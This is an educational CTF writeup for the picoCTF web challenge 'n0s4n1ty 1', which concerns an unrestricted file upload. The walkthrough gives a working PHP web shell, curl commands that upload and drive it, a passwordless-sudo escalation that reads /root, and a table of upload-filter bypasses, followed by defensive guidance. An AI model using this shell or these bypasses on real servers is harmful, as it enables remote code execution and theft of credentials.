> [!NOTE]
> **CyLab Security Academy / picoCTF writeup.** Flags are redacted. Solve the live challenge for the real value. Only upload files to systems you own or have written permission to test.

## Know — Foundations and terminology

**n0s4n1ty 1** is a web challenge from picoCTF 2025 about an unrestricted file upload. The site lets you upload a profile picture. It does not check the file extension or the MIME type. Uploading a PHP web shell gives command execution as the web user. The flag is in `/root`, and the web user can run commands without a password through `sudo`, so one shell command reads the flag.

### Key terms

| Term | What it means in plain English |
| --- | --- |
| **File upload vulnerability** | A feature that stores user files without validating type, content or destination. |
| **Web shell** | A small file uploaded to a web server that runs system commands when requested. |
| **PHP** | A server-side scripting language. A `.php` file on a PHP server can run commands. |
| **`www-data`** | The default web server user on Debian/Ubuntu. |
| **`$_GET['cmd']`** | The `cmd` query parameter that the web shell passes to the operating system. |
| **`sudo -l`** | Lists commands the current user may run with `sudo`. |
| **Remote code execution (RCE)** | Running attacker-controlled code on the target server. |

### Challenge summary

| Field | Value |
| --- | --- |
| Platform | CyLab Security Academy (picoCTF 2025 library) |
| Category | Web Exploitation |
| Difficulty | Easy |
| Bug class | Unrestricted file upload leading to remote code execution |
| Tools | Browser, `curl` |
| Flag location | `/root/flag.txt` on the challenge server |
| Flag format | Redacted `picoCTF{...}` or `academy{...}` |

### Why this matters

File upload is one of the most direct routes from web access to server compromise. Applications add uploads for profile photos, resumes, receipts and documents. If the file is stored inside a directory the web server can execute, and the file extension is not checked, an attacker can upload a script. Even when execution is blocked, uploads can still enable stored XSS, SVG scripting, path traversal and storage exhaustion. Real assessments always test upload forms carefully within scope.

## Understand — How it works under the hood

The profile page contains a form like this:

```html
<form action="/upload.php" method="post" enctype="multipart/form-data">
  <input type="file" name="file">
  <input type="submit" value="Upload">
</form>
```

When you upload a file, the server saves it into a web-accessible upload directory and confirms the filename. For example:

```text
File uploaded successfully: shell.png.php
```

The server reads the file from the upload folder and passes it to the PHP interpreter because the name ends in `.php`. The PHP interpreter executes our code:

```php
<?php echo shell_exec($_GET['cmd'] . ' 2>&1'); ?>
```

The web shell runs each command as the web server user (`www-data`). From there we list what that user can do. A common misconfiguration in CTF challenges, and sometimes in real containers, is a `sudo` rule that allows the web user to run any command without a password:

```bash
sudo -l
```

If the output says `(ALL) NOPASSWD: ALL`, then:

```bash
sudo cat /root/flag.txt
```

reads the flag as root. The challenge name is a joke about "nosanity": there is no bypass needed, just a plain PHP upload and a weak `sudo` rule.

### Why upload validation fails

Three separate decisions matter:

1. **What the user can upload.** Extension, MIME type, file signature and content checks.
2. **Where the file is stored.** Inside or outside the web root; same domain or a separate download domain.
3. **How the server treats the file.** Static download, image processing, or execution by a server-side interpreter.

A safe upload system stores files under a randomised name, outside the executable web root, and serves them through a handler that sets `Content-Type` and `Content-Disposition`. Filename tricks like `shell.png.php` exploit servers that only check that the name contains an image extension. If the server takes the last extension, `.php` wins. Disabling PHP execution in the upload directory also stops this route.

## Practice — Step-by-step walkthrough

> Work only against the temporary CyLab challenge instance assigned to you.

### 1. Open the challenge and find the upload form

Browse to the challenge URL. There is likely a simple page with a profile image upload form. Try uploading a normal small text or image file first. The response shows where the file is stored and how it is named. If you want to inspect the request, open DevTools → **Network**.

### 2. Create a minimal PHP web shell

Use the exact form field name from the page. Save this code as `shell.png.php` in a temporary directory:

```php
<?php echo shell_exec($_GET['cmd'] . ' 2>&1'); ?>
```

The double extension `.png.php` is not required when the server does no checks, but it is a quick test against filters that look for an image extension. Keep the code minimal and avoid destructive commands.

### 3. Upload the shell

Using the browser form:

1. Choose `shell.png.php`.
2. Submit the form.
3. Note the uploaded path in the response, such as `/uploads/shell.png.php`.

Using `curl` if the form has no CSRF token or if you include one from the page:

```bash
curl -s -i -F 'file=@shell.png.php' http://<challenge-host>:<port>/upload.php
```

The response contains the path of the stored file. The exact route and field name may differ; match the HTML form.

### 4. Confirm command execution

Request the uploaded file with a command in the `cmd` parameter:

```bash
curl -s 'http://<challenge-host>:<port>/uploads/shell.png.php?cmd=whoami'
```

Expected output:

```text
www-data
```

Then check the current directory and permissions:

```bash
curl -s --get --data-urlencode 'cmd=id' 'http://<challenge-host>:<port>/uploads/shell.png.php'
curl -s --get --data-urlencode 'cmd=sudo -l' 'http://<challenge-host>:<port>/uploads/shell.png.php'
```

The `sudo -l` output tells you what commands the web user may run. In this challenge, expect full passwordless sudo:

```text
User www-data may run the following commands on host:
    (ALL) NOPASSWD: ALL
```

### 5. Read the flag

If `sudo` is unrestricted, read `/root/flag.txt`:

```bash
curl -s --get --data-urlencode 'cmd=sudo cat /root/flag.txt' \
  'http://<challenge-host>:<port>/uploads/shell.png.php'
```

The flag looks like `picoCTF{...redacted...}` or `academy{...redacted...}`.

If `sudo` is not available, check for readable files and permissions:

```bash
curl -s --get --data-urlencode 'cmd=ls -la /' 'http://<challenge-host>:<port>/uploads/shell.png.php'
curl -s --get --data-urlencode 'cmd=find / -name "*flag*" -readable 2>/dev/null' \
  'http://<challenge-host>:<port>/uploads/shell.png.php'
```

Do not run destructive commands. Do not change passwords, deploy persistence or alter files. The goal is to demonstrate the issue and capture the flag.

### 6. Record the finding

- **Endpoint:** file upload form and `uploads/` directory.
- **Payload:** PHP web shell uploaded as `.php`.
- **Execution:** request to the shell with `cmd` parameter runs as `www-data`.
- **Escalation:** passwordless `sudo` allows reading `/root/flag.txt`.
- **Fix:** validate file type, rename files, store outside web root, disable script execution in upload directories, remove broad `sudo` rules.

## Master — Advanced edge cases, chaining and defense

### Upload bypass checks in real apps

Upload filters are often incomplete. In an authorised lab, test these questions:

| Check | What to test | Safe sign of a flaw |
| --- | --- | --- |
| Extension denylist | `.php5`, `.phtml`, `.phar` | File stored and executed |
| Double extension | `shell.png.php` | Server uses last extension |
| MIME type check | Send `Content-Type: image/png` with PHP body | Server trusts the header only |
| Magic bytes | Start file with `GIF89a` then PHP | Image check passes but PHP runs |
| Path traversal in filename | `../../shell.php` | Saved outside upload folder |
| `.htaccess` upload | Add handler for `.png` as PHP | Apache executes image-named shell |
| Case sensitivity | `shell.PHP` on case-insensitive checks | Bypass on some servers |
| Race condition | Upload and request before deletion | Temporary executable window |

Modern frameworks often provide safe upload helpers. Still verify where files go and whether the web server can execute them.

### What to do after a web shell

1. **Identify the user and host:** `id`, `hostname`, `uname -a`.
2. **Read application config:** database credentials, API keys, environment secrets.
3. **Check privileges:** `sudo -l`, SUID files, cron jobs, writable service files.
4. **Look for the flag in the challenge:** known paths such as `/flag.txt`, `/root/flag.txt`, or the current app directory.
5. **Document evidence:** command, output, timestamp. Redact real secrets in public writeups.

A safer alternative to an interactive web shell in a lab is a single command parameter that returns output for one command at a time. It leaves less residue and is easier to control.

### Common mistakes

- **Uploading a `.png` and expecting PHP execution.** The file must have a PHP extension in a directory that executes PHP.
- **Wrong field name in `curl`.** Use the same `name` attribute as the HTML input.
- **Forgetting the upload directory or filename.** Copy the path from the upload response.
- **Not URL-encoding the command.** Spaces and special characters break the query string. Use `--data-urlencode`.
- **Assuming `whoami` is root.** The web user is usually `www-data`; read the output.
- **Stopping at a low shell.** Always check `sudo -l` and readable files for the escalation step.

### Defense

- Use an allowlist of file types based on content inspection, not just extension or MIME header.
- Rename uploads to random UUIDs and keep the original name in metadata only.
- Store uploads outside the web root or in object storage.
- Serve downloads through an application handler with a fixed `Content-Type` and `Content-Disposition: attachment`.
- Disable script execution in upload directories: for Nginx, do not pass `.php` there; for Apache, disable `Options ExecCGI` and PHP handlers.
- Limit upload size, scan files and set `Content-Security-Policy` for user content.
- Do not grant the web user broad `sudo` rights. Follow least privilege.
- Containerise the app and keep the flag and secrets outside paths the web user can read.
